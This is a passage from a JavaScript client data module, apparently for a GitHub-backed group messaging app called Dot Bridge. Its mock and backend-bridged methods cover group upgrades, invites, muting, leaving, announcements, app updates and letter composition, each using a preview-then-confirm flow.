        base: "a".repeat(40), approved: "a".repeat(40), notes: previewText("preview.upgrade_notes"),
        customized: status.customized, choices: choices, merged_files: files, diffs: diffs,
        overwrite_warning: overwrite ? previewText("preview.upgrade_overwrite_warning") : "",
        can_confirm: groups.conflict.every(function (c) { return c.choice; }) && Object.values(diffs).some(Boolean),
        merge: {
          mode: merging ? "three-way" : (overwrite ? "overwrite" : "standard"),
          original_sha: overwrite ? null : (merging ? "c" : "a").repeat(40),
          original_version: overwrite ? null : "1.1", groups: groups, counts: counts,
          summary: previewCount("preview.upgrade_merge_summary", counts.conflict, counts)
        }
      };
      result.preview_hash = mockHexHash(JSON.stringify(result));
      mockState.upgradePreviews[key] = clone(result);
      return result;
    },

    upgradeBridgeConfirm: function (key, previewHash, confirm, choices) {
      var flag = confirm === undefined ? true : confirm;
      if (isPywebviewPresent()) return callApi("client_upgrade_bridge_confirm", [key, previewHash, flag, choices || null]);
      var group = findMockGroup(key);
      var p = mockState.upgradePreviews[key];
      if (!group || group.readonly || flag !== true || !p || p.preview_hash !== previewHash) {
        return Promise.resolve({ ok: false, error: previewText("preview.preview_and_confirm_again") });
      }
      var answers = Object.assign({}, p.choices, choices);
      if (Object.keys(answers).length !== p.merge.counts.conflict || p.merge.groups.conflict.some(function (item) {
        return !["group", "template"].includes(answers[item.id]) || (item.choice && item.choice !== answers[item.id]);
      })) return Promise.resolve({ ok: false, error: previewText("preview.choose_each_conflict") });
      if (!p.merge.counts.add && !Object.values(answers).includes("template")) {
        return Promise.resolve({ ok: false, error: previewText("preview.merge_nothing_new") });
      }
      delete mockState.upgradePreviews[key];
      var errParam = getQueryParam("upgrade_error");
      var shouldFail = (errParam === "1" && key === "moonfen/trail-map") || (errParam && errParam !== "1" && errParam === key);
      if (shouldFail) {
        return Promise.resolve({ ok: false, error: previewText("preview.remote_changed") });
      }
      group.upgraded = true;
      group.keptCustom = p.merge.mode === "three-way";
      var sha = key === "moonfen/field-notes" ? "b".repeat(40) : mockHexHash("upgrade:" + key + ":" + previewHash).slice(0, 40);
      return Promise.resolve({ ok: true, key: key, version: "2.0", sha: sha });
    },

    invitePreview: function (key, login) {
      var cleanLogin = typeof login === "string" ? login.trim() : "";
      if (isPywebviewPresent()) {
        return callApi("client_invite_preview", [key, cleanLogin]);
      }
      if (!cleanLogin || !/^[A-Za-z0-9](?:[A-Za-z0-9-]{0,38})$/.test(cleanLogin)) {
        return Promise.resolve({ ok: false, error: previewText("preview.github_login_invalid") });
      }
      var groupObj = findMockGroup(key);
      if (!groupObj) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_not_added") });
      }
      if (groupObj.readonly) {
        return Promise.resolve({ ok: false, error: previewText("preview.invite_readonly_group") });
      }
      if (cleanLogin.toLowerCase() === "notfound") {
        return Promise.resolve({ ok: false, error: previewText("preview.github_user_missing") });
      }
      var already = (groupObj.members || []).some(function (m) {
        return String(m).toLowerCase() === cleanLogin.toLowerCase();
      });
      if (already) {
        return Promise.resolve({ ok: false, error: previewText("preview.invite_already_member") });
      }
      var ownerType = groupObj.group.indexOf("demo/") === 0 ? "User" : "Organization";
      var inviteNote = previewText(ownerType === "Organization" ? "preview.invite_note_org" : "preview.invite_note_user",
        { login: cleanLogin });
      /* i18n-exempt-begin: preview user content (the @mention comment as it is posted on GitHub) */
      var comment = "@" + cleanLogin + " 你已加入群聊仓库 " + groupObj.group + "。请安装 Dot Bridge：（安装链接）" +
        "\n装好后在侧边栏“＋ 添加群组”粘贴本仓库链接加入。";
      if (ownerType === "Organization") comment += "加入后会自动获得写权限。";
      /* i18n-exempt-end */
      var previewHash = mockHexHash("invite:" + groupObj.group + ":" + cleanLogin + ":" + ownerType + ":" + inviteNote + ":" + comment);
      var receipt = {
        key: groupObj.group,
        branch: "main",
        base: "25de488e57b7b2269efdde77c5745007014964ce",
        login: cleanLogin,
        owner_type: ownerType,
        github_invite_note: inviteNote,
        github_invite_comment: comment,
        files: {},
        preview_hash: previewHash
      };
      mockState.invitePreviews[groupObj.group] = clone(receipt);
      return Promise.resolve(Object.assign({ ok: true }, clone(receipt)));
    },

    inviteConfirm: function (key, login, previewHash, confirm) {
      var flag = confirm === true;
      if (isPywebviewPresent()) {
        return callApi("client_invite_confirm", [key, login, previewHash, flag]);
      }
      if (!flag || typeof previewHash !== "string" || !previewHash) {
        return Promise.resolve({ ok: false, error: previewText("preview.invite_confirm_first") });
      }
      var groupObj = findMockGroup(key);
      if (!groupObj) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_not_added") });
      }
      var saved = mockState.invitePreviews[groupObj.group];
      if (!saved || saved.preview_hash !== previewHash || saved.login !== login) {
        return Promise.resolve({ ok: false, error: previewText("preview.preview_hash_mismatch") });
      }
      if (String(login || "").toLowerCase() === "pushfail") {
        return Promise.resolve({ ok: false, error: previewText("preview.invite_failed") });
      }
      delete mockState.invitePreviews[groupObj.group];
      return Promise.resolve({
        ok: true,
        key: groupObj.group,
        status: "已邀请",  // i18n: wire
        message: previewText("preview.invite_sent_to", { name: login }),
        github_invite: "sent",
        sha: null
      });
    },

    // The group info card (bridgeadmin.edit_group_info): GROUP.md with these fields, previewed, then pushed. The
    // preview takes a name of 1 to 40 characters and refuses a read-only group or fields that change nothing.
    groupInfoPreview: function (key, name, purpose, project) {
      var fields = { name: typeof name === "string" ? name.trim() : "", purpose: purpose,
                     project: typeof project === "string" ? project.trim() : "" };
      if (isPywebviewPresent()) {
        return callApi("client_group_info_preview", [key, fields.name, fields.purpose, fields.project]);
      }
      var groupObj = findMockGroup(key);
      if (!groupObj) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_not_added") });
      }
      if (groupObj.readonly) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_info_readonly") });
      }
      if (!fields.name || fields.name.length > 40) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_info_name_invalid") });
      }
      var now = groupObj.info || {};
      if (now.name === fields.name && now.purpose === fields.purpose && (now.project || "") === fields.project) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_info_unchanged") });
      }
      var text = "---\nname: " + fields.name + "\npurpose: " + fields.purpose + "\n" +
        (fields.project ? "project: " + fields.project + "\n" : "") + "---\n";
      var receipt = Object.assign({ key: groupObj.group, branch: "main",
        base: "25de488e57b7b2269efdde77c5745007014964ce" }, fields, {
        files: { ".bridge/GROUP.md": text },
        preview_hash: mockHexHash("group-info:" + groupObj.group + ":" + text)
      });
      mockState.groupInfoPreviews[groupObj.group] = clone(receipt);
      return Promise.resolve(Object.assign({ ok: true }, clone(receipt)));
    },

    groupInfoConfirm: function (key, name, purpose, project, previewHash, confirm) {
      var flag = confirm === true;
      if (isPywebviewPresent()) {
        return callApi("client_group_info_confirm", [key, name, purpose, project, previewHash, flag]);
      }
      if (!flag || typeof previewHash !== "string" || !previewHash) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_info_confirm_first") });
      }
      var groupObj = findMockGroup(key);
      if (!groupObj) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_not_added") });
      }
      var saved = mockState.groupInfoPreviews[groupObj.group];
      if (!saved || saved.preview_hash !== previewHash) {
        return Promise.resolve({ ok: false, error: previewText("preview.preview_hash_mismatch") });
      }
      delete mockState.groupInfoPreviews[groupObj.group];
      // As on this device right after its own push: the group goes by the new name unless it was renamed here.
      groupObj.info = { name: saved.name, purpose: saved.purpose, project: saved.project };
      groupObj.group_name = saved.name;
      if (!groupObj.renamed) groupObj.label = saved.name;
      return Promise.resolve(Object.assign({ ok: true, sha: mockHexHash("pushed:" + previewHash).slice(0, 40),
        label: groupObj.label }, clone(groupObj.info), { key: groupObj.group }));
    },

    // The mute card (bridgeadmin.mute): the user's own row of the member list, previewed, then pushed. Muting puts
    // "已静音（date）" in the platform cell; unmuting puts back the cell from before (or what was typed).
    mutePreview: function (key, on, platform) {
      var typed = typeof platform === "string" ? platform : null;
      if (isPywebviewPresent()) {
        return callApi("client_mute_preview", [key, on === true, typed]);
      }
      var groupObj = findMockGroup(key);
      if (!groupObj) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_missing") });
      }
      var cells = groupObj.platforms || {};
      var before = cells[groupObj.me] || "Windows";
      var after = on === true ? "已静音（2032-04-11）"  // i18n: preview
        : (typed && typed.trim() ? typed.trim() : (groupObj.mute_prev_cell || "Windows"));
      var waiting = on === true ? (groupObj.pending || 0) : 0;
      var receipt = {
        key: groupObj.group,
        on: on === true,
        platform: on === true ? null : after,
        cell: after,
        row_before: "| " + groupObj.me + " | " + before + " |",
        row_after: "| " + groupObj.me + " | " + after + " |",
        files: { ".bridge/contracts.md": "" },
        waiting: waiting,
        lines: on === true
          ? [previewText("preview.mute_others"), previewText("preview.mute_here", { n: waiting }),
            previewText("preview.mute_review")]
          : [previewText("preview.unmute_note")],
        preview_hash: mockHexHash("mute:" + groupObj.group + ":" + String(on === true) + ":" + after)
      };
      mockState.mutePreviews[groupObj.group] = clone(receipt);
      return Promise.resolve(Object.assign({ ok: true }, clone(receipt)));
    },

    muteConfirm: function (key, on, previewHash, platform, confirm) {
      var flag = confirm === true;
      if (isPywebviewPresent()) {
        return callApi("client_mute_confirm", [key, on === true, previewHash,
          typeof platform === "string" ? platform : null, flag]);
      }
      var groupObj = findMockGroup(key);
      var saved = groupObj && mockState.mutePreviews[groupObj.group];
      if (!flag || !saved || saved.preview_hash !== previewHash) {
        return Promise.resolve({ ok: false, error: previewText("preview.preview_hash_mismatch_redo") });
      }
      delete mockState.mutePreviews[groupObj.group];
      var cells = groupObj.platforms || (groupObj.platforms = {});
      if (saved.on) {
        groupObj.mute_prev_cell = cells[groupObj.me] || "Windows";
        groupObj.new = 0;
        groupObj.pending = 0;
      }
      cells[groupObj.me] = saved.cell;
      groupObj.muted = saved.on;
      return Promise.resolve({ ok: true, key: groupObj.group, on: saved.on, muted: saved.on,
        sha: mockHexHash("pushed:" + previewHash).slice(0, 40) });
    },

    // Whether letters of the people ticked in this group go to the AI by themselves, and why they cannot now; on and
    // names (all that are ticked) save it. Both answer {group, on, paused, members: [{name, trusted}], ready, why}.
    autoHandoff: function (group) {
      if (isPywebviewPresent()) return callApi("client_auto_handoff", [group]);
      var groupObj = findMockGroup(group);
      return Promise.resolve(groupObj ? mockAutoState(groupObj) : { ok: false, error: previewText("preview.group_missing") });
    },

    setAutoHandoff: function (group, on, names) {
      if (isPywebviewPresent()) return callApi("client_set_auto_handoff", [group, on === true, names]);
      var groupObj = findMockGroup(group);
      if (!groupObj || autoPreset === "fail") {
        return Promise.resolve({ ok: false, error: previewText(groupObj ? "preview.op_failed" : "preview.group_missing") });
      }
      groupObj.auto_handoff = { on: on === true, from: names.slice() };
      return Promise.resolve(mockAutoState(groupObj));
    },

    leaveGroupPreview: function (key) {
      if (isPywebviewPresent()) {
        return callApi("client_leave_group_preview", [key]);
      }
      var groupObj = findMockGroup(key);
      if (!groupObj) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_missing") });
      }
      var localOnly = Boolean(groupObj.readonly);
      var desc = previewText(localOnly ? "preview.leave_desc_local" : "preview.leave_desc");
      if (groupObj.workdir && groupObj.session_hooks !== false) {
        // As the backend says it: leaving takes back what was written into the working folder.
        desc = previewText("preview.leave_also", { text: desc,
          more: previewText("preview.leave_workdir", { folder: groupObj.workdir }) });
      }
      var previewHash = mockHexHash("leave:" + groupObj.group + ":" + String(localOnly) + ":" + desc);
      var receipt = {
        key: groupObj.group,
        description: desc,
        local_only: localOnly,
        preview_hash: previewHash
      };
      mockState.leavePreviews[groupObj.group] = clone(receipt);
      return Promise.resolve(Object.assign({ ok: true }, clone(receipt)));
    },

    leaveGroupConfirm: function (key, previewHash, confirm) {
      var flag = confirm === true;
      if (isPywebviewPresent()) {
        return callApi("client_leave_group_confirm", [key, previewHash, flag]);
      }
      if (!flag || typeof previewHash !== "string" || !previewHash) {
        return Promise.resolve({ ok: false, error: previewText("preview.leave_confirm_first") });
      }
      var saved = mockState.leavePreviews[key];
      if (!saved || saved.preview_hash !== previewHash) {
        return Promise.resolve({ ok: false, error: previewText("preview.preview_hash_mismatch_redo") });
      }
      var before = mockState.groups.length;
      mockState.groups = mockState.groups.filter(function (g) {
        return g && g.group !== key;
      });
      if (mockState.groups.length === before) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_missing") });
      }
      delete mockState.leavePreviews[key];
      delete mockState.messagesByGroup[key];
      mockState.warnings = (mockState.warnings || []).filter(function (w) {
        return w && w.group !== key;
      });
      mockState.starred = (mockState.starred || []).filter(function (s) {
        return s && s.group !== key;
      });
      if (mockState.active_group === key) {
        mockState.active_group = (mockState.groups[0] && mockState.groups[0].group) || null;
        mockState.active_focus = null;
        if (!mockState.active_group) {
          mockState.chat_open = false;
        }
      }
      syncMockCounts();
      return Promise.resolve({
        ok: true,
        key: key,
        status: "已退出",  // i18n: wire
        local_only: Boolean(saved.local_only)
      });
    },

    notices: function () {
      if (isPywebviewPresent()) {
        return callApi("client_notices", []);
      }
      var cutoff = Math.floor(Date.now() / 1000) - 30 * 86400;
      var recent = (mockState.noticesAll || []).filter(function (n) {
        return n && typeof n.at === "number" && n.at >= cutoff;
      });
      var unread = recent.filter(function (n) { return !n.read; }).length;
      return Promise.resolve(clone({
        ok: true,
        unread: unread,
        notices: recent
      }));
    },

    markNoticesRead: function (ids) {
      if (isPywebviewPresent()) {
        return callApi("client_mark_notices_read", [ids]);
      }
      (mockState.noticesAll || []).forEach(function (n) {
        if (n && (!ids || ids.includes(n.id))) n.read = true;
      });
      return Promise.resolve({ ok: true });
    },

    markNoticesUnread: function (ids) {
      if (isPywebviewPresent()) {
        return callApi("client_mark_notices_unread", [ids]);
      }
      (mockState.noticesAll || []).forEach(function (n) {
        if (n && ids.includes(n.id)) n.read = false;
      });
      return Promise.resolve({ ok: true });
    },

    noticeHistory: function (offset, limit) {
      var safeOffset = typeof offset === "number" && offset >= 0 ? Math.floor(offset) : 0;
      var safeLimit = typeof limit === "number" && limit > 0 ? Math.floor(limit) : 50;
      if (isPywebviewPresent()) {
        return callApi("client_notice_history", [safeOffset, safeLimit]);
      }
      var all = mockState.noticesAll || [];
      return Promise.resolve(clone({
        ok: true,
        total: all.length,
        notices: all.slice(safeOffset, safeOffset + safeLimit)
      }));
    },

    adminGroups: function (refresh) {
      var flag = Boolean(refresh);
      if (isPywebviewPresent()) {
        return callApi("admin_groups", [flag]);
      }
      /* i18n-exempt-begin: preview user content (group names) */
      var specs = [
        { group: "moonfen/field-notes", fallbackLabel: "月沼观测站", admin: true },
        { group: "moonfen/trail-map", fallbackLabel: "栈道地图组", admin: true },
        { group: "moonfen/sketchbook", fallbackLabel: "水鸟绘本组", admin: false }
      ];
      /* i18n-exempt-end */
      var groups = [];
      specs.forEach(function (spec) {
        var found = findMockGroup(spec.group);
        if (found) {
          groups.push({
            group: found.group,
            label: found.label || spec.fallbackLabel,
            admin: spec.admin
          });
        }
      });
      return Promise.resolve(clone({
        ok: true,
        groups: groups
      }));
    },

    announcePreview: function (groups, text) {
      var groupList = Array.isArray(groups)
        ? groups.filter(function (g) { return typeof g === "string" && g.trim(); })
        : [];
      var cleanText = typeof text === "string" ? text : "";
      if (isPywebviewPresent()) {
        return callApi("announce_preview", [groupList, cleanText]);
      }
      if (!groupList.length) {
        return Promise.resolve({ ok: false, error: previewText("preview.announce_pick_group") });
      }
      if (!cleanText.trim()) {
        return Promise.resolve({ ok: false, error: previewText("preview.announce_empty") });
      }
      if (cleanText.length > 2000) {
        return Promise.resolve({ ok: false, error: previewText("preview.announce_too_long", { max: 2000 }) });
      }
      var adminKeys = {
        "moonfen/field-notes": true,
        "moonfen/trail-map": true
      };
      var previewGroups = [];
      var labelsByKey = {};
      for (var i = 0; i < groupList.length; i += 1) {
        var gKey = groupList[i];
        var gObj = findMockGroup(gKey);
        if (!gObj || !adminKeys[gKey]) {
          return Promise.resolve({ ok: false, group: gKey, error: previewText("preview.announce_not_admin") });
        }
        var gLabel = gObj.label || gObj.group;
        labelsByKey[gKey] = gLabel;
        previewGroups.push({
          group: gKey,
          label: gLabel,
          preview_hash: mockHexHash("announce:" + gKey + ":" + cleanText),
          exposure: gObj.exposure || "private"
        });
      }
      var overallHash = mockHexHash("announce:" + groupList.join(",") + ":" + cleanText);
      mockState.announcePreviews[overallHash] = {
        groups: groupList.slice(),
        labels: labelsByKey,
        text: cleanText,
        preview_hash: overallHash,
        sent: {}
      };
      return Promise.resolve(clone({
        ok: true,
        groups: previewGroups,
        text: cleanText,
        preview_hash: overallHash
      }));
    },

    announceSend: function (groups, text, previewHash) {
      var groupList = Array.isArray(groups)
        ? groups.filter(function (g) { return typeof g === "string" && g.trim(); })
        : [];
      var cleanText = typeof text === "string" ? text : "";
      var hash = typeof previewHash === "string" ? previewHash : "";
      if (isPywebviewPresent()) {
        return callApi("announce_send", [groupList, cleanText, hash]);
      }
      if (!groupList.length || !cleanText.trim() || !hash) {
        return Promise.resolve({ ok: false, error: previewText("preview.announce_incomplete") });
      }
      var saved = mockState.announcePreviews[hash];
      if (!saved || saved.text !== cleanText || JSON.stringify(saved.groups) !== JSON.stringify(groupList)) {
        return Promise.resolve({ ok: false, error: previewText("preview.announce_preview_changed"), code: "preview_changed" });
      }
      var nowSec = Math.floor(Date.now() / 1000);
      var results = [];
      groupList.forEach(function (gKey, idx) {
        if (!saved.sent[gKey]) {
          saved.sent[gKey] = true;
          var gObj = findMockGroup(gKey);
          var gLabel = (gObj && gObj.label) || (saved.labels && saved.labels[gKey]) || gKey;
          mockState.noticesAll.unshift({
            id: "notice-ann-" + Date.now() + "-" + idx,
            key: gKey,
            label: gLabel,
            kind: "announcement",
            title: "",
            text: cleanText,
            at: nowSec,
            read: true,
            sender: mockState.me || "mistfin"
          });
        }
        results.push({ group: gKey, ok: true });
      });
      delete mockState.announcePreviews[hash];
      return Promise.resolve(clone({
        ok: true,
        results: results
      }));
    },

    setHotkey: function (hotkey) {
      var parsed = parseHotkey(typeof hotkey === "string" ? hotkey : "");
      if (!parsed.ok) {
        return Promise.resolve({ ok: false, error: parsed.error });
      }
      if (isPywebviewPresent()) {
        return callApi("set_hotkey", [parsed.canonical]);
      }
      mockState.hotkey = parsed.canonical;
      writeStorage(HOTKEY_KEY, parsed.canonical);
      return Promise.resolve({ ok: true, hotkey: parsed.canonical });
    },

    saveRemarks: function (remarks, group) {
      var cleaned = {};
      Object.keys(remarks || {}).forEach(function (k) {
        var val = String(remarks[k] || "").trim().slice(0, 32);
        cleaned[k] = val;
      });
      if (isPywebviewPresent()) {
        return callApi("set_remarks", [cleaned, group]);
      }
      var stored = {};
      Object.keys(cleaned).forEach(function (k) {
        if (cleaned[k]) stored[k] = cleaned[k];
      });
      mockState.remarks[group] = clone(stored);
      writeStorage(REMARKS_KEY, mockState.remarks);
      return Promise.resolve({ ok: true, remarks: clone(stored) });
    },

    uninstall: function () {
      if (isPywebviewPresent()) return callApi("client_uninstall", []);
      return Promise.resolve({ ok: true, code: "preview" });
    },

    setTray: function (enabled) {
      var flag = Boolean(enabled);
      if (isPywebviewPresent()) {
        return callApi("set_tray_enabled", [flag]);
      }
      mockState.tray_enabled = flag;
      writeStorage(TRAY_KEY, flag);
      return Promise.resolve({ ok: true, code: "ok" });
    },

    setBackend: function (id) {
      if (isPywebviewPresent()) {
        return callApi("set_backend", [id]);
      }
      mockState.backend = setupMock.backend = id;
      setupMock.choice_required = false;
      writeStorage(BACKEND_KEY, id);
      return Promise.resolve({
        ok: true,
        message: previewText("preview.backend_set", { label: mockBackendLabel(id) })
      });
    },

    setLanguage: function (id) {
      if (isPywebviewPresent()) {
        return callApi("set_language", [id]);
      }
      mockState.language = id;
      if (setupMock) setupMock.language = id;
      writeStorage(LANG_KEY, id);
      // The backend answers in the language it has just switched to. The sidebar switches the page before it
      // shows the message, so the text is worked out when it is read.
      return Promise.resolve(localized({ ok: true }, "message", "preview.language_set",
        { label: findLabel(mockState.languages, id) }));
    },

    updateStatus: function () {
      if (isPywebviewPresent()) return callApi("client_update_status", []);
      var mode = getQueryParam("update");
      var available = mode === "available";
      return Promise.resolve({
        ok: true, code: mode === "error" ? "unverified" : "ok", current: "0.10.0", available: available ? "0.11.0" : null,
        notes: available ? previewText("preview.update_notes") : "", can_install: available,
        last_check: Math.floor(Date.now() / 1000), error: mode === "error" ? "unverified" : null,
        error_code: mode === "error" ? "unverified" : null
      });
    },

    updateCheckNow: function () {
      if (isPywebviewPresent()) return callApi("client_update_check_now", []);
      return DotBridgeData.updateStatus();
    },

    updatePreview: async function () {
      if (isPywebviewPresent()) return callApi("client_update_preview", []);
      var status = await DotBridgeData.updateStatus();
      if (!status.available) {
        return status.error === "unverified"
          ? { ok: false, error: previewText("preview.update_unverified"), code: "unverified" }
          : { ok: false, error: previewText("preview.update_none_verified"), code: "no_update" };
      }
      var aiMode = getQueryParam("update_ai");
      var modelOpinion = status.notes;
      var analysisError = null;
      var analysisCode = null;
      if (aiMode === "none") {
        // No AI backend chosen: the backend says so and marks it.
        modelOpinion = null;
        analysisError = previewText("preview.update_no_ai");
        analysisCode = "no_ai";
      } else if (aiMode === "error") {
        modelOpinion = null;
        analysisError = previewText("preview.update_analysis_unavailable");
      } else if (aiMode === "pending") {
        modelOpinion = null;
        analysisError = "pending";
      }
      return {
        ok: true, code: "ok", version: status.available, notes: status.notes, can_install: true,
        files: { added: ["swall/new.py"], modified: ["swall/notices.py"], removed: ["swall/old.py"] },
        model_opinion: modelOpinion, opinion_label: previewText("preview.update_opinion_label"),
        analysis_error: analysisError, analysis_code: analysisCode, preview_hash: "a".repeat(64)
      };
    },

    updateInstall: function (previewHash, confirm) {
      if (isPywebviewPresent()) return callApi("client_update_install", [previewHash, confirm === true]);
      if (confirm !== true) {
        return Promise.resolve({ ok: false, error: previewText("preview.update_confirm_required"), code: "confirm_required" });
      }
      // As the backend: no update to install, or a preview other than the one shown.
      if (getQueryParam("update") !== "available" || previewHash !== "a".repeat(64)) {
        return Promise.resolve({ ok: false, error: previewText("preview.update_preview_changed"), code: "preview_changed" });
      }
      if (getQueryParam("update_install_error") === "1") {
        return Promise.resolve({ ok: false, error: previewText("preview.update_sha_mismatch"), code: "sha_mismatch" });
      }
      return Promise.resolve({ ok: true, code: "launched", result: "launched", version: "0.11.0" });
    },

    scanNow: function () {
      if (isPywebviewPresent()) {
        return callApi("client_scan_now", []);
      }
      return mockScanNow();
    },

    composePreview: function (group, recipients, letterType, subject, body, mention, replyTo) {
      var toList = Array.isArray(recipients) ? recipients.slice() : [];
      var cleanType = letterType || "提问";  // i18n: wire
      var cleanSubject = typeof subject === "string" ? subject : "";
      var cleanBody = typeof body === "string" ? body : "";
      var cleanMention = Boolean(mention);
      var cleanReplyTo = replyTo || null;
      if (!toList.length) {
        return Promise.resolve({ ok: false, error: previewText("preview.recipient_required") });
      }
      if (!cleanBody.trim()) {
        return Promise.resolve({ ok: false, error: previewText("preview.body_required") });
      }
      if (isPywebviewPresent()) {
        return callApi("client_compose_preview", [
          group,
          toList,
          cleanType,
          cleanSubject,
          cleanBody,
          cleanMention,
          cleanReplyTo
        ]);
      }
      var previewLines = [
        "---",
        "from: " + mockState.me,
        "to: " + toList.join(", "),
        "mention: " + (cleanMention ? "是" : "否"),  // i18n: preview (the letter format's mention values)
        "type: " + cleanType
      ];
      if (cleanReplyTo) {
        previewLines.push("reply_to: " + cleanReplyTo);
      }
      previewLines.push("---", cleanBody);
      return Promise.resolve({
        ok: true,
        filename: "mock-" + Date.now() + ".md",
        text: previewLines.join("\n"),
        sha256: mockHexHash(previewLines.join("\n")),
        to: toList,
        type: cleanType,
        mention: cleanMention,
        reply_to: cleanReplyTo,
        warnings: [],
        status_path: null,
        status_line: null,
        status_sha256: null,
        exposure: (findMockGroup(group) || {}).exposure || "private"
      });
    },

    composeSend: function (
      group,
      recipients,
      letterType,
      subject,
      body,
      mention,
      expectedFilename,
      expectedSha256,
      replyTo,
      expectedStatusSha256,
      replaceId
    ) {
      var toList = Array.isArray(recipients) ? recipients.slice() : [];
      var cleanType = letterType || "提问";  // i18n: wire
      var cleanSubject = typeof subject === "string" ? subject : "";
      var cleanBody = typeof body === "string" ? body : "";
      var cleanMention = Boolean(mention);
      var cleanReplyTo = replyTo || null;
      var cleanStatusSha = expectedStatusSha256 || null;

      if (isPywebviewPresent()) {
        return callApi("client_compose_send", [
          group,
          toList,
          cleanType,
          cleanSubject,
          cleanBody,
          cleanMention,
          expectedFilename,
          expectedSha256,
          cleanReplyTo,
          cleanStatusSha,
          replaceId || null
        ]);
      }

      var targetGroup = group || (mockState.groups[0] && mockState.groups[0].group) || "moonfen/field-notes";
      if (!mockState.messagesByGroup[targetGroup]) {
        mockState.messagesByGroup[targetGroup] = [];
      }
      var fname = expectedFilename || ("mock-" + Date.now() + ".md");
      var key = targetGroup + "/inbox/" + fname;
      var msg = {
        key: key,
        group: targetGroup,
        filename: fname,
        folder: "inbox",
        time: new Date().toISOString().slice(0, 19),
        from: mockState.me,
        sender: mockState.me,
        to: toList,
        type: cleanType,
        mention: cleanMention,
        reply_to: cleanReplyTo || "",
        title: cleanSubject || (cleanReplyTo ? "回复消息" : cleanType + "消息"),  // i18n: preview (a title in the letter)
        summary: cleanBody.slice(0, 200),
        read_by_me: null,
        read_by: [],
        readers: toList.slice(),
        readers_total: toList.length,
        unread: false,
        queue_key: null,
        pending: false,
        is_new: true,
        risk_level: null,
        key_points: [],
        reply_count: 0,
        starred: false
      };
      mockState.mockBodies[key] = cleanBody;
      mockState.messagesByGroup[targetGroup].push(msg);
      if (cleanReplyTo) {
        var parent = mockState.messagesByGroup[targetGroup].find(function (m) {
          return m.filename === cleanReplyTo;
        });
        if (parent) {
          parent.reply_count = (parent.reply_count || 0) + 1;
        }
      }
      return Promise.resolve({
        ok: true,
        message: previewText(cleanReplyTo ? "preview.reply_pushed" : "preview.letter_pushed")
      });
    },

    /* ====== Setup Wizard & API Backend Methods ====== */

    setupHealth: function () {
      if (isPywebviewPresent()) return callApi("client_setup_health", []);
      var both = getQueryParam("health") === "2";
      var issues = [];
      if (both || (setupMock.gh.available && !setupMock.github.logged_in && !setupMock.github.offline)) {
        issues.push({ step: "github", code: "gh_login", message: previewText("transfer.login") });
      }
      if (both) issues.push({ step: "ai", code: "cli_missing", message: previewText("transfer.cli") });
      return Promise.resolve(issues);
    },

    groupProjectFolders: function () {
      if (isPywebviewPresent()) return callApi("client_group_project_folders", []);
      return Promise.resolve(mockState.groups.map(mockFolderRow));
    },

    openProjectFolder: function (group) {
      if (isPywebviewPresent()) return callApi("client_open_project_folder", [group]);
      var g = findMockGroup(group);
      if (g && mockProjectFolder(g).exists) return Promise.resolve({ ok: true });
      return Promise.resolve({ ok: false, error: g && g.workdir
        ? previewText("transfer.folder_missing")
        : previewText("transfer.unlinked") });
    },

    openSetupWizard: function (step) {
      if (isPywebviewPresent()) {
        return callApi("open_setup_wizard", step == null ? [] : [step]);
      }
      if (step === "ai" && !nativeCard && typeof window.location.assign === "function") {
        var query = new URLSearchParams({preview: "1", step: step, lang: setupMock.language,
          state: setupMock.preset, portable: setupMock.portable ? "1" : "0"});
        window.location.assign("setup.html?" + query);
        return Promise.resolve({ok: true});
      }
      return Promise.resolve({
        ok: false,
        error: setupMockMsg(mockState.language, "open_wizard_mock")
      });
    },

    setupFinish: function () {
      if (isPywebviewPresent()) {
        return waitForPywebviewApi().then(function (api) {
          if (api && typeof api.setup_finish === "function") {
            return callApi("setup_finish", []);
          }
          return { ok: false };
        });
      }
      if (!computeSetupReady(setupMock) || setupMock.choice_required || !buildSetupBackendOptions(setupMock).options.some(function (o) { return o.id === setupMock.backend && o.available; })) {
        return Promise.resolve({ ok: false, error: previewText("preview.setup_not_ready") });
      }
      return Promise.resolve({ ok: true, project_folders: mockState.groups.map(mockFolderRow) });
    },

    setupLater: function () {
      if (isPywebviewPresent()) {
        if (!pywebviewReady) return closeWindow();
        return waitForPywebviewApi().then(function (api) {
          if (api && typeof api.setup_later === "function") {
            return callApi("setup_later", []);
          }
          return { ok: false };
        });
      }
      return Promise.resolve({ ok: false });
    },

    // The wizard's minimize button: the backend sends the window to the taskbar or the Dock. A preview page
    // is not a window and stays as it is.
    setupMinimize: function () {
      if (isPywebviewPresent()) {
        return waitForPywebviewApi().then(function (api) {
          if (api && typeof api.setup_minimize === "function") {
            return callApi("setup_minimize", []);
          }
          return { ok: false };
        });
      }
      return Promise.resolve({ ok: true, minimizing: false });
    },

    listSetupMockPresets: function () {
      return SETUP_PRESETS.slice();
    },

    getSetupMockPreset: function () {
      return setupMock ? setupMock.preset : "missing";
    },

    setSetupMockPreset: function (preset) {
      if (isPywebviewPresent()) return "live";
      var next = SETUP_PRESETS.indexOf(preset) !== -1 ? preset : "missing";
      var prevLang = setupMock ? setupMock.language : "zh";
      setupMock = createSetupMockState(next);
      setupMock.language = prevLang;
      if (setupMock.github && setupMock.github.plaintext) {
        setupMock.github.error = setupMockMsg(prevLang, "plaintext_err");
      }
      return setupMock.preset;
    },

    preferences: function () {
      if (isPywebviewPresent()) {
        return callApi("client_preferences", []);
      }
      return Promise.resolve(clone({
        ok: true,
        language: setupMock.language,
        languages: [
          { id: "zh", label: "中文" },  // i18n: lang-name
          { id: "en", label: "English" },
          { id: "ja", label: "日本語" }  // i18n: lang-name
        ],
        // With ?handoff= the pages it is for (the sidebar, the chat and a device's messages) agree on it.
        handoff_targets: handoffPreset in HANDOFF_PREVIEW ? mockDrawerTargets()
          : mockTargetView(setupMock.handoff_options, setupMock.handoff_target, setupMock.backend),
        default_workdir: setupMock.default_workdir, code: "ok",
        project_instructions: setupMock.project_instructions !== false,
        global_instructions: setupMock.global_instructions !== false,
        global_instructions_preview: mockGlobalPreview(),
